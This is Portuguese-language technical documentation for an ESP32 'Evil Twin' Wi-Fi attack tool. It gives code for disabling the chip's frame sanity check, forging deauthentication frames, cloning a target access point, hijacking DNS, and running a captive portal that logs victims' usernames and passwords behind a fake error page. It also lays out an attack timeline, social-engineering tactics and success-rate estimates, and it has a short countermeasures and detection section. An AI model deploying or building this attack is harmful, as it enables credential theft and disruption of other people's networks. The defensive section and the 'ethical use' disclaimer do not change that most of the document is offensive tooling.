# 🎭 Documentação Técnica: ESP32 Evil Twin Attack

## 📋 Visão Geral Arquitetural

O ESP32 Evil Twin Attack é uma implementação sofisticada que combina múltiplas técnicas de ataque WiFi:

```
┌─────────────────────────────────────────────────────────────┐
│                    ESP32 EVIL TWIN SYSTEM                   │
├─────────────────────────────────────────────────────────────┤
│  🎯 DEAUTH ENGINE     🎭 CLONE ENGINE     🕸️ CAPTIVE PORTAL │
│  ├─ Frame injection  ├─ AP replication   ├─ DNS hijacking   │
│  ├─ Promiscuous mode ├─ BSSID spoofing   ├─ HTTP server     │
│  └─ Sniffer callback └─ Channel sync     └─ Credential trap │
├─────────────────────────────────────────────────────────────┤
│               📡 WiFi Management Layer                      │
│  ├─ 802.11 Frame handling                                   │
│  ├─ Channel switching                                       │
│  └─ Interface management (AP/STA modes)                     │
├─────────────────────────────────────────────────────────────┤
│                🌐 Network Stack                             │
│  ├─ WebServer (Port 80)  - Control interface               │
│  ├─ DNSServer (Port 53)  - Traffic redirection             │
│  └─ HTTP Server (Port 8080) - Captive portal               │
└─────────────────────────────────────────────────────────────┘
```

## 🔧 Componentes Técnicos Detalhados

### 1. **Deauth Engine** (`deauth.cpp`)

#### Bypass de Proteção ESP32
```cpp
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    return 0;  // CRÍTICO: Desabilita verificação de segurança
}
```

**Por que funciona:**
- ESP32 valida frames antes de transmitir
- Função original bloqueia frames maliciosos
- Override força aceitação de qualquer frame

#### Estrutura do Frame de Deauth
```cpp
typedef struct {
    uint8_t frame_control[2] = { 0xC0, 0x00 };  // Management + Deauth
    uint8_t duration[2];                         // Duração
    uint8_t station[6];                          // MAC cliente alvo
    uint8_t sender[6];                           // MAC AP falsificado
    uint8_t access_point[6];                     // BSSID real
    uint8_t fragment_sequence[2] = { 0xF0, 0xFF }; // Sequência
    uint16_t reason;                             // Código razão
} deauth_frame_t;
```

#### Sniffer Promíscuo
```cpp
IRAM_ATTR void sniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
    // 1. Intercepta todo tráfego WiFi
    // 2. Filtra comunicação cliente ↔ AP
    // 3. Extrai MACs reais
    // 4. Constrói frame malicioso
    // 5. Transmite 16x para garantir recepção
}
```

### 2. **Clone Engine** (`evil_twin.cpp`)

#### Replicação Perfeita de AP
```cpp
void clone_target_network(int network_index) {
    String ssid = WiFi.SSID(network_index);           // SSID idêntico
    target_network.channel = WiFi.channel(network_index); // Canal idêntico
    target_network.auth_mode = WiFi.encryptionType(network_index);
    uint8_t* bssid = WiFi.BSSID(network_index);       // BSSID real
    
    // ESP32 se torna clone indistinguível
    WiFi.softAP(target_network.ssid, "", target_network.channel);
}
```

#### Sequência de Ataque
```cpp
void start_evil_twin_attack(int network_index) {
    // FASE 1: Deautenticação (3s)
    clone_target_network(network_index);
    start_deauth(network_index, DEAUTH_TYPE_SINGLE, 1);
    delay(3000);
    
    // FASE 2: Clonagem
    stop_deauth();
    WiFi.softAPdisconnect(true);
    WiFi.softAP(target_network.ssid, "", target_network.channel);
    
    // FASE 3: Captive Portal
    start_captive_portal();
}
```

### 3. **Captive Portal** (`evil_twin.cpp`)

#### DNS Hijacking
```cpp
void start_captive_portal() {
    dns_server.start(53, "*", WiFi.softAPIP());  // Redireciona TUDO
    // google.com → 192.168.4.1
    // facebook.com → 192.168.4.1  
    // qualquer.site → 192.168.4.1
}
```

#### HTTP Handlers
```cpp
captive_server.on("/", []() {
    String html = generate_login_page();  // Página convincente
    captive_server.send(200, "text/html", html);
});

captive_server.on("/login", HTTP_POST, []() {
    String username = captive_server.arg("username");
    String password = captive_server.arg("password");
    log_credentials(username.c_str(), password.c_str());  // CAPTURA!
    
    String html = generate_error_page();  // Simula erro
    captive_server.send(200, "text/html", html);
});
```

#### Página de Login Profissional
```html
<!-- Interface convincente com gradientes modernos -->
<style>
    body { 
        background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
        font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Arial;
    }
    .container { 
        background: white;
        border-radius: 12px;
        box-shadow: 0 8px 32px rgba(0,0,0,0.1);
        backdrop-filter: blur(10px);  /* Efeito moderno */
    }
</style>
```

## 🎯 Fluxo de Execução Completo

### Timeline de Ataque (Exemplo Real)

```
T+0s    🎭 Usuário seleciona rede "MinhaRede WiFi" (#3)
T+1s    📋 ESP32 clona dados: SSID, Canal 6, BSSID AA:BB:CC:DD:EE:FF
T+2s    🎯 Inicia deauth: 16 frames/cliente detectado
T+2.1s  📱 iPhone recebe deauth falsificado do "AP real"
T+2.2s  ❌ iPhone desconecta automaticamente
T+2.3s  📱 Android recebe deauth, desconecta
T+5s    🛑 Para deauth, inicia clonagem
T+6s    📡 ESP32 cria AP: "MinhaRede WiFi" (sem senha)
T+7s    🕸️ Captive portal ativo em 192.168.4.1:8080
T+8s    🔍 iPhone procura rede conhecida
T+9s    💡 iPhone encontra "MinhaRede WiFi" (ESP32)
T+10s   🔗 iPhone conecta ao ESP32 (pensa que é o AP real)
T+11s   🌐 iPhone tenta acessar google.com
T+12s   🔄 DNS redireciona para 192.168.4.1:8080
T+13s   📄 iPhone recebe página de "reautenticação"
T+30s   👤 Usuário digita: admin / senha123
T+31s   🎯 ESP32 captura credenciais!
T+32s   ❌ Página simula "erro de login"
T+35s   🔄 Usuário tenta novamente...
```

## 🧠 Aspectos Psicológicos do Ataque

### 1. **Engenharia Social Técnica**
- **SSID idêntico**: Usuário reconhece rede "conhecida"
- **Conexão automática**: Dispositivos conectam sem intervenção
- **Página profissional**: Design convincente reduz suspeitas
- **Erro simulado**: Usuário culpa "problema técnico"

### 2. **Fatores de Sucesso**
- **Timing**: Ataque durante uso ativo da rede
- **Localização**: Proximidade física ao alvo
- **Persistência**: Múltiplas tentativas de captura
- **Credibilidade**: Interface indistinguível de páginas reais

## 🔍 Análise de Vulnerabilidades Exploradas

### 1. **802.11 Protocol Flaws**
```
❌ Management frames não autenticados
❌ Clientes confiam em BSSID spoofado
❌ Ausência de verificação de integridade
❌ Reconexão automática em redes "conhecidas"
```

### 2. **Device Behavior**
```
📱 iOS: Reconecta automaticamente em SSIDs conhecidos
🤖 Android: Exibe notificação de "login necessário"
💻 Windows: Abre navegador automaticamente
🍎 macOS: Solicita credenciais via popup nativo
```

### 3. **Human Factors**
```
👤 Usuários confiam em redes "familiares"
👤 Páginas de login são consideradas normais
👤 Erros técnicos são aceitos como comuns
👤 Pressa leva a menor verificação de segurança
```

## 🛡️ Contramedidas e Detecção

### 1. **Contramedidas Técnicas**

#### 802.11w (PMF) - Protected Management Frames
```cpp
// Rede protegida rejeitará nosso ataque:
if (network_has_pmf_enabled()) {
    if (!verify_management_frame_integrity(deauth_frame)) {
        reject_frame();  // ✅ Bloqueia deauth malicioso
        return;
    }
}
```

#### WPA3 + SAE
```cpp
// WPA3 oferece proteção adicional:
- Simultaneous Authentication of Equals (SAE)
- Forward secrecy
- Protection against offline dictionary attacks
- Resistance to key recovery attacks
```

### 2. **Detecção de Ataques**

#### WIDS (Wireless Intrusion Detection System)
```
🚨 Múltiplos APs com mesmo SSID
🚨 Deauth frames anômalos
🚨 Mudanças súbitas de BSSID
🚨 Tráfego suspeito de management frames
```

#### Monitoramento Manual
```bash
# Comando para detectar APs duplicados:
airodump-ng wlan0mon | grep "MinhaRede"

# Resultado suspeito:
# BSSID             SSID
# AA:BB:CC:DD:EE:FF MinhaRede  ← AP real
# 11:22:33:44:55:66 MinhaRede  ← ⚠️ EVIL TWIN!
```

### 3. **Proteções para Usuários**

#### Configurações Recomendadas
```
✅ Desabilitar conexão automática
✅ Usar VPN sempre ativa
✅ Verificar certificados SSL
✅ Suspeitar de páginas de login inesperadas
✅ Monitorar notificações de "nova rede"
```

## 📊 Métricas de Performance

### Uso de Recursos ESP32
```
📈 RAM: 52,464 bytes (16.0% de 320KB)
💾 Flash: 799,381 bytes (61.0% de 1.3MB)
⚡ CPU: ~60% durante modo promíscuo
🔋 Consumo: ~200mA (modo ativo)
```

### Tempos de Resposta
```
⏱️ Deauth → Desconexão: 100-500ms
⏱️ Clone AP → Disponível: 2-3s
⏱️ Captive portal → Ativo: 1s
⏱️ DNS hijack → Redirecionamento: <100ms
```

### Taxa de Sucesso (Estimada)
```
📊 Redes sem PMF: ~85-95%
📊 Dispositivos antigos: ~90-98%
📊 Usuários não técnicos: ~70-80%
📊 Ambientes corporativos: ~20-40%
```

## 🎯 Conclusão Técnica

O ESP32 Evil Twin Attack representa uma **implementação completa** de múltiplas vulnerabilidades do protocolo 802.11 e comportamento humano. Sua efetividade deriva da **combinação letal** de:

1. **Exploração técnica**: Bypass de proteções, spoofing de frames
2. **Engenharia social**: Interface convincente, timing preciso
3. **Persistência**: Múltiplas tentativas, captura automática

É uma **demonstração poderosa** das vulnerabilidades inerentes ao WiFi e da importância de **contramedidas modernas** como 802.11w e WPA3.

**Use responsavelmente para fins educacionais e testes éticos!** 🎭🔐
